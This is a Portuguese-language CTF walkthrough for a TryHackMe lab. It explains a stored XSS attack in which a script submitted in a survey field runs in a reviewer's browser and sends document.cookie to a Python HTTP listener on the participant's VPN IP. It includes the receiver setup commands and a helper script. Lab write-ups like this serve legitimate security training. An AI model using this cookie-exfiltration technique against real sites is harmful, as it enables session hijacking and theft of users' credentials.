# Cupid's Matchmaker

Na sala [Cupid's Matchmaker](https://tryhackme.com/room/lafb2026e3), uma equipe de revisão lê as respostas de um formulário de perfil. O campo de texto é mostrado ao revisor sem neutralizar HTML e JavaScript. Assim, um script salvo no formulário executa no navegador do revisor e pode enviar o cookie dele para um receptor controlado pelo participante.

Use uma Kali conectada à VPN do TryHackMe ou a AttackBox. Inicie a **Lab Machine** e anote seu IP. A aplicação responde na porta `5000`.

```bash
export TARGET='IP_DA_LAB_MACHINE'
curl -i "http://$TARGET:5000/"
```

## 1. Reconhecer o formulário

A página principal liga para `/survey`. Inspecione os campos do formulário. Os obrigatórios são `name`, `age`, `gender`, `seeking`, `ideal_date`, `describe_yourself` e `looking_for`; `dealbreakers` é opcional.

```bash
curl -s "http://$TARGET:5000/survey" |
  grep -E '<form|<input|<select|<textarea'
```

O texto da sala diz que pessoas reais revisam cada resposta. Isso indica que o conteúdo da pesquisa será exibido em outra sessão. O teste abaixo usa `ideal_date` para verificar se o navegador dessa sessão executa JavaScript inserido por um usuário.

## 2. Preparar o receptor na VPN

Identifique o IP da interface VPN da Kali. No nosso teste, a rota para a Lab Machine usava `tun0`. Crie uma pasta vazia e inicie um servidor HTTP restrito a esse IP, em um segundo terminal:

```bash
ip route get "$TARGET"
export VPN_IP='IP_DA_INTERFACE_VPN'
mkdir -p /tmp/cupids-callback
python3 -m http.server 8000 --bind "$VPN_IP" --directory /tmp/cupids-callback
```

O servidor registra no terminal as requisições recebidas. A pasta vazia impede que ele sirva arquivos da sua pasta de trabalho.

## 3. Enviar a pesquisa com o teste XSS

Em outro terminal, use o [script da pesquisa](scripts/cupids_matchmaker_survey.py) ou reproduza seu `POST /survey`. Passe a URL da VM e a URL do receptor na VPN:

```bash
python3 scripts/cupids_matchmaker_survey.py \
  "http://$TARGET:5000" "http://$VPN_IP:8000"
```

O script preenche os campos comuns e insere em `ideal_date` um elemento `<script>` que cria uma imagem apontando para `http://$VPN_IP:8000/?c=` mais o valor de `document.cookie`, codificado para URL. Aguarde a revisão automática. No terminal do receptor, uma linha `GET /?c=...` confirma que o JavaScript executou. Decodifique a parte depois de `c=` como URL; o cookie contém `flag=THM{...}`. Envie a flag ao campo da sala e encerre o receptor com `Ctrl+C`.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the flag? | Pendente |

## Arquivos auxiliares

- [cupids_matchmaker_survey.py](scripts/cupids_matchmaker_survey.py) - Automatiza as requisições ao formulário de pesquisa.
